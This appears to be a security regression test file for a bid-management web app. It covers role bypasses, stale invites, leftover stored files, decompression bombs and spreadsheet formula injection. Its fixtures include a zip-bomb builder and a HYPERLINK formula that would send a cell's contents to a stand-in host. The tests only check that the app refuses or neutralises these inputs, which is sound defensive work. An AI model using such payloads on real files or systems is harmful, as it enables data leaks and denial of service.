"""Gaps an independent security review found: role bypasses, files that unpack to a huge size, leftovers."""
import io
import sys
import uuid
import zipfile
from types import SimpleNamespace as N

import pytest
from sqlalchemy import select

from app.models import BidPackFile, CompanyFact, Tender
from app.services import office_files
from app.services.storage import get_storage_backend
from tests.platform_helpers import auth, client, company, db_session, join

pytestmark = pytest.mark.asyncio


async def outsider(tenant_id, role):
    _, user_id, _ = await company()
    return user_id, await join(user_id, tenant_id, role)


async def test_a_viewer_cannot_bring_facts_in_through_a_guest_session():
    t, _, _ = await company()
    _, viewer = await outsider(t, "viewer")
    async with client() as c:
        guest = (await c.post("/api/auth/anonymous")).json()
        await c.post("/api/company/facts", headers=auth(guest["access_token"]),
                     json={"fact_category": "financial", "fact_key": "net_worth", "raw_value": "Rs 999 crore"})
        r = await c.post("/api/auth/migrate", headers=auth(viewer), json={"anon_session_id": guest["anon_session_id"]})
        assert r.status_code == 403
        assert (await c.get("/api/auth/me", headers=auth(viewer))).status_code == 200
        assert (await c.post("/api/auth/logout", headers=auth(viewer))).status_code < 300
    async with db_session() as db:
        assert (await db.execute(select(CompanyFact.id).where(CompanyFact.tenant_id == t))).first() is None


async def test_only_managers_see_the_activity_log():
    t, _, owner = await company()
    async with client() as c:
        for role in ("viewer", "member"):
            assert (await c.get("/api/auth/audit-logs", headers=auth((await outsider(t, role))[1]))).status_code == 403
        assert (await c.get("/api/auth/audit-logs", headers=auth(owner))).status_code == 200


@pytest.mark.parametrize("how", ["removed", "demoted"])
async def test_a_removed_admin_leaves_no_invite_open(how):
    t, _, owner = await company()
    admin_id, admin = await outsider(t, "admin")
    email = f"alt_{uuid.uuid4().hex[:8]}@example.in"
    _, _, second = await company(email=email)
    async with client() as c:
        inv = (await c.post("/api/team/invites", json={"email": email, "role": "admin"}, headers=auth(admin))).json()
        if how == "removed":
            await c.delete(f"/api/team/members/{admin_id}", headers=auth(owner))
        else:
            await c.patch(f"/api/team/members/{admin_id}", json={"role": "member"}, headers=auth(owner))
        r = await c.post("/api/team/invites/accept", json={"token": inv["accept_url"].split("token=")[1]}, headers=auth(second))
    assert r.status_code == 404


async def test_deleting_a_tender_deletes_its_uploaded_bid_papers():
    t, _, owner = await company()
    async with db_session() as db:
        tender = Tender(tenant_id=t, title="Road", status="ready")
        db.add(tender)
        await db.flush()
        key = f"{t}/{tender.id}/signed.pdf"
        db.add(BidPackFile(tenant_id=t, tender_id=tender.id, filename="signed.pdf", size_bytes=3, storage_key=key))
        await db.commit()
    await get_storage_backend().put(key, b"%PDF secret")
    async with client() as c:
        assert (await c.delete(f"/api/tenders/{tender.id}", headers=auth(owner))).status_code == 200
    with pytest.raises(Exception):
        await get_storage_backend().get(key)


def _zip(name: str, size: int) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(name, b" " * size)
    return out.getvalue()


async def test_a_small_file_that_unpacks_to_a_huge_one_is_refused_before_it_is_opened():
    from app.services.bidpack.service import read_upload
    from app.services.boq_parse import read_workbook
    from app.services.docx_text import read_docx

    doc, book = _zip("word/document.xml", 40_000_000), _zip("xl/worksheets/sheet1.xml", 40_000_000)
    assert max(len(doc), len(book)) < 100_000
    for read in (lambda: read_docx(doc), lambda: read_workbook(book, False), lambda: office_files.open_docx(_zip("word/media/a.png", 90_000_000))):
        with pytest.raises(office_files.OfficeFileTooLarge):
            read()
    assert read_upload("a.docx", doc) == (None, "") and read_upload("a.xlsx", book) == (None, "")


async def test_one_long_text_in_every_cell_does_not_pile_up():
    import openpyxl
    from app.services.bidpack.service import read_upload

    wb = openpyxl.Workbook()
    for _ in range(500):
        wb.active.append(["x" * 30_000] * 40)
    out = io.BytesIO()
    wb.save(out)
    assert len(read_upload("a.xlsx", out.getvalue())[1]) <= 200_000


async def test_text_in_an_old_xls_never_becomes_a_formula(monkeypatch):
    import openpyxl
    from app.services.bidpack.boq_export import fill_original

    rows = [["Description", "Qty", "Rate", "Amount", "Note"], ["Earthwork", 10, "", "", '=HYPERLINK("http://x/?"&C2,"open")']]
    sheet = N(name="B", nrows=2, ncols=5, cell_value=lambda r, c: rows[r][c], merged_cells=[])
    monkeypatch.setitem(sys.modules, "xlrd", N(open_workbook=lambda file_contents: N(sheets=lambda: [sheet])))
    out = fill_original("b.xls", b"\xd0\xcf\x11\xe0", [N(description="Earthwork", quantity=10, quoted_rate=7, estimated_rate=None,
                                                        amount=None, item_no="1", unit="cum", remarks=None)])
    cell = openpyxl.load_workbook(io.BytesIO(out.content)).active["E2"]
    assert (cell.data_type, cell.value) == ("s", rows[1][4])
